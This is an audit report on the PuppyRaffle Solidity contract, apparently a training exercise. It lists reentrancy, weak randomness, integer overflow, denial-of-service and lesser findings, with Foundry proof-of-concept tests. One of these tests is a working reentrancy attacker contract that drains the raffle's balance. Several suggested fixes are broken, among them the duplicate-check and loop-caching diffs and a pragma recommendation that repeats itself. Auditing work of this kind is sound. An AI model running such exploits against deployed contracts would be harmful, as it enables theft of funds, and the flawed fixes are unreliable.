
# High

### [H-1] Reentrancy: Reentrancy attack in `PuppyRaffle::refund`  allowns entrant to drain raffle balance.

**Description** The `PuppyRaffle::refund` function does not follow CEI (checks , Effects , Interactions) and as a result , enables single participants to drain the all the conttract balance.

In the `PuppyRaffle::refund` function , we first make an external call to the `msg.sender` address and only after making that external call do we update the `PuppyRaffle::players` array.

```javascript

    function refund(uint256 playerIndex) public {

        // written-skipped MEV
        address playerAddress = players[playerIndex];
        require(playerAddress == msg.sender, "PuppyRaffle: Only the player can refund");
        require(playerAddress != address(0), "PuppyRaffle: Player already refunded, or is not active");

@>      payable(msg.sender).sendValue(entranceFee);
@>      players[playerIndex] = address(0); 

        emit RaffleRefunded(playerAddress);
    }

```

A player who has entered the raffle could have a `fallback/receive` that call the `PuppyRaffle::refund` again and claim another refund . They could continue the cycle till the all contract is drained.

**Impact** All fees paid by raffle entrants could be stolen by the milicious participant.

**Proof Of Concept**
1. User enters the raffle
2. Attacker sets up a contract with a `fallback` function that call `PuppyRaffle::refund`
3. Attacker enters the raffle 
4. Attacker calls `PuppyRaffle::refund` from their attack contract , draining the contract balance.
   
**Proof of Code**

<details>
<summary>code</summary>

place the follwing into `PuppyRaffleTest.t.sol` 

```javascript

    function test_reentrancyRefund() public  {
        address[] memory players = new address[](4);
        players[0] = playerOne;
        players[1] = playerTwo;
        players[2] = playerThree;
        players[3] = playerFour; 
        puppyRaffle.enterRaffle{value: entranceFee*4}(players);
        
        ReentrancyAttacker attackerContract= new ReentrancyAttacker(puppyRaffle);
        address attackUser = makeAddr("attackUser");
        vm.deal(attackUser, entranceFee);
        
        uint256 startingAttackContractBalance=address(attackerContract).balance;
        uint256 startingContractBalance=address(puppyRaffle).balance;

        // attack 
        vm.prank(attackUser);
        attackerContract.attack{value:entranceFee}();
        
        console.log("starting attacker contract balance: ", startingAttackContractBalance);
        console.log("starting Contract Balance: ", startingContractBalance);

        console.log("ending attacker contract balance: ", address(attackerContract).balance);
        console.log("ending Contract Balance: ", address(puppyRaffle).balance);

    }

```


And this contract as well outside the `PuppyRaffleTest.t.sol::PuppyRaffleTest`

```javascript

    contract ReentrancyAttacker{
        PuppyRaffle puppyRaffle;
        uint256 entranceFee;
        uint256 attackerIndex;

        constructor(PuppyRaffle _puppyRaffle){
            puppyRaffle = _puppyRaffle;
            entranceFee=_puppyRaffle.entranceFee();
        }

        function attack() external payable{
            address[] memory players=new address[](1);
            players[0] = address(this);
            puppyRaffle.enterRaffle{value:entranceFee}(players);

            attackerIndex=puppyRaffle.getActivePlayerIndex(address(this));
            puppyRaffle.refund(attackerIndex); 
        }
        
        function _stealMoney() internal{
            if(address(puppyRaffle).balance >= entranceFee){
                puppyRaffle.refund(attackerIndex);
            }
        }
        receive() external payable{
            _stealMoney();
        }

        fallback() external payable{
            _stealMoney();
        }
}

```
</details>


**Rcommended Mitigations** To prevent this, we should have the `PuppyRaffle::refund` function update the `PuppyRaffle::players` array before making an external call. Addtionally, we should move the event emission up as well.

```diff

    function refund(uint256 playerIndex) public {

        address playerAddress = players[playerIndex];
        require(playerAddress == msg.sender, "PuppyRaffle: Only the player can refund");
        require(playerAddress != address(0), "PuppyRaffle: Player already refunded, or is not active");

+        players[playerIndex] = address(0);
+        emit RaffleRefunded(playerAddress);
        payable(msg.sender).sendValue(entranceFee);

-        players[playerIndex] = address(0);
-        emit RaffleRefunded(playerAddress);
    }
```

### [H-2]  Weak Randomness allow users to influence or predict the winner and influence or predict the winning puppy.

**Description** Hashing `msg.sender`, `block.timestamp`, and `block.difficulty` together creates a predictable find number. A predictable random number is not a good number. Malicious users can manipulate these values or know them ahead of time to choose the winner of the raffle themselves.

*Note:* This additional mean user can front-run this function and call `refund` if they see they are not winner.  

**Impact** Any user can influence the winner of the raffle, winning the money and selecting the `rarest` puppy.
Making the entire raffle worthless if it becomes gas war as to who wins the raffles. 

**Proof Of Concept**

1. Validators can know ahead of them `msg.sender` and `block.difficulty` and use that to predict when/how to participate. see the [solidity blog on prevrandao](https://soliditydeveloper.com/prevrandao) `block.diffculty` was recently replaced with `block.prevrandao`.
2. User can mine/manipulate their `msg.sender` value to result in their address being used to generate the winner.
3. User can revert their `selectWinner` transaction if they don't like the winner or resulting puppy.

Using on-chain values as a randomness seed is a [well-documented attack vector](https://medium.com/better-programming/how-to-generate-truly-random-numbers-in-solidity-and-blockchain-9ced6472dbdf) in the blockchain space .

using this link to see [POC](https://github.com/crytic/slither/wiki/Detector-Documentation#weak-prng). 

**Rcommended Mitigations** Consider using a cryptographically provable random number generator such as chainlink VRF -> [chainlink-VRF](https://docs.chain.link/vrf).


### [H-3] Integer Overflow of `PuppyRaffle::totalFees` loses fee.

**Description** In Solidity versions prior to `0.8.0` integers were subject to integer overflows.

```javascript
    uint64 myVar= type(uint64).max
    // 18446744073709551615

    myVar +=1;
    // myVar will be 0.
```

**Impact** In `PuppyRaffle::selectWinner`, `totalFees` are accumulated for the `feeAddress` to collect later in `PuppyRaffle::withdrawFees`. However, if the `totalFees` variable overflows, the `feeAdress` may not collect the correct amount of fees, leaving fee permenently stuck in the contract.

**Proof Of Concept**

1. we conclude the raffle with 4 players.
2. we then have 89 players enter the new raffle, and conclude the raffle.
3. `totalFees` will be:
```javascript
    totalFees= totalFees + uint64(fee);
    // Aka
    expected = 93000000000000000000;
    
    // but recieved 
    recieved = 153255926290448384
    // because of overflow
```
4. you will not be able to withdraw, due to the in `PuppyRaffle::withdrawFees`;

```javascript
    require(address(this).balance == uint256(totalFees), "PuppyRaffle: There are currently players active!");
    uint256 feesToWithdraw = totalFees;
```

Altought you could use `selfdestruct` to send Eth to this contract in order for the values to match and withdraw the fees, this is clearly not the intended design of the protocol. At some point , there will be too much `balance` in the contract that the above `require` will be impossible to hit. 

<details>
<summary>Code</summary>

```javascript
function testTotalFeesOverflow() public playersEntered {
        // We finish a raffle of 4 to collect some fees
        vm.warp(block.timestamp + duration + 1);
        vm.roll(block.number + 1);
        puppyRaffle.selectWinner();
        uint256 startingTotalFees = puppyRaffle.totalFees();
        // startingTotalFees = 800000000000000000

        // We then have 89 players enter a new raffle
        uint256 playersNum = 89;
        address[] memory players = new address[](playersNum);
        for (uint256 i = 0; i < playersNum; i++) {
            players[i] = address(i);
        }
        puppyRaffle.enterRaffle{value: entranceFee * playersNum}(players);
        // We end the raffle
        vm.warp(block.timestamp + duration + 1);
        vm.roll(block.number + 1);

        // And here is where the issue occurs
        // We will now have fewer fees even though we just finished a second raffle
        puppyRaffle.selectWinner();

        uint256 endingTotalFees = puppyRaffle.totalFees();
        console.log("ending total fees", endingTotalFees);
        assert(endingTotalFees < startingTotalFees);
        console.log("Expected fee", (entranceFee * 4) + (entranceFee * playersNum));
        uint256 totalFees = puppyRaffle.totalFees();
        console.log("total Fees: ", totalFees);
        // We are also unable to withdraw any fees because of the require check
        vm.expectRevert("PuppyRaffle: There are currently players active!");
        puppyRaffle.withdrawFees();
    }
```
</details>

**Rcommended Mitigations**

1. use newer version of solidity, and a `uint256` instead of `uint64` for `PuppyRaffle::totalFees`.
2. you could also use `safeMath` library of Openzepplin for version 0.7.6 of solidity, however you would still have a hard time with `uint64` type if too many fees are collected.
3. remove the balance check from `PuppyRaffle::withdrawFees()` .
```diff
-   require(address(this).balance == uint256(totalFees), "PuppyRaffle: There are currently players active!");
```

there are more attack vectors with that final require, so we recommend removing it regardless.



# Medium

### [M-1] Denial of Services: Looking through players array to check for duplicates in `PuppyRaffle::enterRaffle` is a potential denial of Service (DoS), incrementing gas cost for future enttrants

IMPACT: MEDIUM 
LIKELIHOOD: MEDIUM


**Description**The `PuppyRaffle::enterRaffle` function loops through the `players` array to check for duplicates.however, the longer the `PuppyRaffle::players` array is, the more checks a new player will have to make. This means the gas cost for player who enter right when the raffle stats will be dramatically lower than those who enter later. Every additional address in the `players` array, is an addtional check the loop will have to make.

```javascript
// @audit DoS attack
@>        for (uint256 i = 0; i < players.length - 1; i++) {
            for (uint256 j = i + 1; j < players.length; j++) {
                require(players[i] != players[j], "PuppyRaffle: Duplicate player");
            }
        }
```



**Impact**The gas costs for the raffle entrants wil greatly increase as more player enter the raffle.Discouraging later user from entering, and causing a rush at the of a raffle to be one of the first entrants in the queue.

An attacker might make the `PuppyRaffle::entrants` array so big, that no one else enters, guranteeing themselves the win.

**Proof Of Concept**
if we have 2 sets of 100 players enter , the gas costs wil be as such:
- 1st 100 players: ~6503272
- 2nd 100 players: ~18995515
  
This more than 3x more expensive for the second 100 players.
<details>
<summary>POC</summary>

place the following test into `PuppyRaffleTest.t.sol`

```javascript
        function test_denialOfService() public {
        // address[] memory players = new address[](1);
        // players[0] = playerOne;
        // puppyRaffle.enterRaffle{value: entranceFee}(players);
        // assertEq(puppyRaffle.players(0), playerOne);

        vm.txGasPrice(1);

        uint256 playersNum =100;
        address[] memory players= new address[](playersNum);
        for (uint256 i=0; i < playersNum; i++) {
            players[i] = address(i);
        }

        // see how much gas it cost
        uint256 gasStart = gasleft();
        puppyRaffle.enterRaffle{value: entranceFee * playersNum}(players);
        uint256 gasEnd = gasleft();

        uint256 gasUsedFirst = (gasStart - gasEnd) * tx.gasprice;
        console.log("Gas cost of the first 100 players: ", gasUsedFirst);
        console.log("Gas start 1: ",gasStart);

        // now for the second 100 players
        address[] memory players2= new address[](playersNum);
        for (uint256 i=0; i < playersNum; i++) {
            players2[i] = address(i + playersNum);
        }

        // see how much gas it cost
        uint256 gasStart2 = gasleft();
        puppyRaffle.enterRaffle{value: entranceFee * playersNum}(players2);
        uint256 gasEnd2 = gasleft();

        uint256 gasUsedSecond = (gasStart2 - gasEnd2) * tx.gasprice;
        console.log("Gas cost of the second 100 players: ", gasUsedSecond);
        console.log("Gas start 1: ", gasStart2);

        assert(gasUsedFirst < gasUsedSecond);
    }

```

</details>



**Rcommended Mitigations**

1. considering allowing duplicates. User can make a new wallet addressess anyways.so a duplicate does not prevent the same person from entering multiple times, only the same wallet address.

2. Consider using mappming check for duplicates, This would allow constant time lookup of whether a user has already entered.

```diff
+ mapping(address => uint256) public addressToRaffleId;
+ uint256 public raffleId=0;
.
.
.

function enterRaffle(address[] memory newPlayers) public payable {
        // q were custom reverts a thing in 0.7.6 of solidity?
        // what if it's 0?
        require(msg.value == entranceFee * newPlayers.length, "PuppyRaffle: Must send enough to enter raffle");
        for (uint256 i = 0; i < newPlayers.length; i++) {
            players.push(newPlayers[i]);
+            addressToRaffleId[newPlayers[i]]= raffleId;
        }

    
-       // check for the duplicates 
+       // check for duplicates only for the new players.
        for (uint256 i = 0; i < newPlayers.length - 1; i++) {
            require(addressToRaffleId[newPlayers[i]] != raffleId, "PuppyRaffle: Duplicate player");
        }
        emit RaffleEnter(newPlayers);
    }

-    for (uint256 i = 0; i < players.length - 1; i++) {
-            for (uint256 j = i + 1; j < players.length; j++) {
-                 require(players[i] != players[j], "PuppyRaffle: Duplicate player");
-            }
-    }
.
.
.
    function selectWinner() external {
+       raffleId = raffle + 1;
        require(block.timestamp >= raffleStartTime + raffleDuration, "PuppyRaffle: Raffle not over");
```

Alternatively, you could use [OpenZeppline's `EnumrableSet` library]
(https://docs.openzeppelin.com/contracts/3.x/api/utils#EnumerableSet)


### [M-3] smart contract wallets raffle winners withot a `recieve` and `fallback` function will block the start of a new contest.

**Description** The `PuppyRaffle::selectWinner` function is responsible for resetting the lottery. However , if the the winner is a smart contract wallet that rejects payment, the lottery would not be abla to restart.

User could easily call the `PuppyRaffle::selectWinner` function again and non wallet entrants could enter , it could cost alot due to the duplicate check and a lottery reset could get very challenging.

**Impact** The `PuppyRaffle::selectWinner` function could revert many times, making a lottery reset difficult.

Also, true winners would not get paid out and someone else could take their money!

**Proof Of Concept**
1. 10 smart contracts wallet enter the lottery without a fallback or recieve function.
2. The lottery ends.
3. The `selectWinner` function would not work, even though the lottery is over. 

**Rcommended Mitigations** there are few options to mitigate this issue.

1. do not allow smart contracts wallet entrants (not recommended)
2. create a mapping of addresses -> payout amounts so winner can pull their funds out themselves with new `claimPrize` function, putting the ownes on the winner to claim their prize.
   
> pull over push

# Low
 
### [L-1] `PuppyRaffle::getActivePlayerIndex` returns 0 for non-existent players and for player at index 0, causing a player at index 0 to incorrectly think they have not entered the raffle.


**Description** If a player is in the `PuppyRaffle::Players` array at index 0, this will return 0. but acccording to the natspec, it will return 0 if the player is not in the array.

```javascript

    function getActivePlayerIndex(address player) external view returns (uint256) {
        for (uint256 i = 0; i < players.length; i++) {
            if (players[i] == player) {
                return i;
            }
        }
        return 0;
    }
```
**Impact** A player at index 0 may incorrectly think they have not entered the raffle, and attempt to raffle again, waisting gas.

**Proof Of Concept**
1. User enters the Raffle, they are the first enterant.
2. `PuppyRaffle::getActivePlayerIndex` returns 0.
3. User can think they have not entered correctly due to the function documentation and attept to enter raffle again.

<details>
<summary>POC</summary>

place the following code into `PuppyRaffleTest.t.sol`

```javascript

    function testCheckTheActivePlayerIndex() public{
        address[] memory players= new address[](3);
        players[0] = playerOne;
        players[1] = playerTwo; 
        players[2] = playerThree;

        puppyRaffle.enterRaffle{value:entranceFee*3}(players);

        uint256 indexOfPlayerOne= puppyRaffle.getActivePlayerIndex(playerOne);
        assertEq(indexOfPlayerOne, 0);

        uint256 indexOfNonActivePlayer = puppyRaffle.getActivePlayerIndex(playerFour);
        assertEq(indexOfNonActivePlayer, 0);

    }

```
</details>

**Rcommended Mitigations** The easiest recommendation would be revert if the player is not in the array instead of returning 0.

The better solution is to return `int256 ` whereby function return `-1` if the player is not active.

# Gas

### [G-1] Unchanged state variaables should be declared immutable or constant

Reading from storage is much more expansive than reading from a constant or immutable variable.

Instances:
- `PuppyRaffle::raffleDuration` should be `immutable` 
- `PuppyRaffle::commonImageUri` should be `constant` 
- `PuppyRaffle::rareImageUri` should be `constant`
- `PuppyRaffle::legendaryImageUri` should be `constant`

### [G-2] Storage variable in a loop should be chached

Everytime you call `players.length` you read from storage instead of memory which is more gas efficient

```diff
+        uint256 playersLength = palyers.length;
-        for (uint256 i = 0; i < players.length - 1; i++) {
+        for (uint256 i = 0; i < playersLength - 1; i++) {
-           for (uint256 j = i + 1; j < players.length; j++) {
+           for (uint256 j = 0; j < playersLength - 1; j++) {
                require(players[i] != players[j], "PuppyRaffle: Duplicate player");
            }
        }
```
 
# Informational

### [I-1] Solidity pragma should be specific not wide

Consider using a specific version of solidity in your contracts instead of a wide version.
for example, instead of  `pragma solidity ^0.8.0`, use `pragma solidity ^0.8.0`

- Found in src/PuppyRaffle.sol: 2
  
### [I-2] Using an outdated version of solidty is not recommended.

please use newer version like `0.8.18`

solc frequently releases new compiler versions. Using an old version prevents access to new Solidity security checks. We also recommend avoiding complex pragma statement.

**Recommendation**
Deploy with a recent version of Solidity (at least `0.8.0`) with no known severe issues.

Use a simple pragma version that allows any of these versions. Consider using the latest version of Solidity for testing.

please see [slither] (https://github.com/crytic/slither/wiki/Detector-Documentation#incorrect-versions-of-solidity) documentation for more information


### [I-3]: Missing checks for `address(0)` when assigning values to address state variables

Check for `address(0)` when assigning values to address state variables.

<details><summary>2 Found Instances</summary>


- Found in src/PuppyRaffle.sol [Line: 73](src/PuppyRaffle.sol#L73)

	```solidity
	        feeAddress = _feeAddress;
	```

- Found in src/PuppyRaffle.sol [Line: 220](src/PuppyRaffle.sol#L220)

	```solidity
	        feeAddress = newFeeAddress;
	```

</details>

### [I-4] does not follow CEI, which is not a best practice.

It's best to keep code clean and follow CEI (checks, Effect , Interaction).

```diff 

-    (bool success,) = winner.call{value: prizePool}("");
-    require(success, "PuppyRaffle: Failed to send prize pool to winner");
    _safeMint(winner, tokenId);
+    (bool success,) = winner.call{value: prizePool}("");
+    require(success, "PuppyRaffle: Failed to send prize pool to winner");

```

### [I-5] use of "magic" Number is discouraged

it can be confusing to see number literals in codebase, it's much more readable if the numbers are given a name.

Examples:
```javascript
    uint256 prizePool = (totalAmountCollected * 80) / 100;
    uint256 fee = (totalAmountCollected * 20) / 100;
```

Instead, you could use
```diff
+    uint256 public constant PRIZE_POOL = 80;
+    uint256 public constant FEE_PERCENTAGE = 20;
+    uint256 public constant POOL_PRICISION = 100;
-    uint256 prizePool = (totalAmountCollected * 80) / 100;
-    uint256 fee = (totalAmountCollected * 20) / 100;
+    uint256 prizePool = (totalAmountCollected * PRIZE_POOL) / POOL_PRICISION;
+    uint256 fee = (totalAmountCollected * FEE_PERCENTAGE) / POOL_PRICISION;
```

### [I-6] State changes are missing events.


### [I-7] `PuppyRaffle::_isActivePlayer` is never used and it should be removed.


**Description**

**Impact**

**Proof Of Concept**

**Rcommended Mitigations**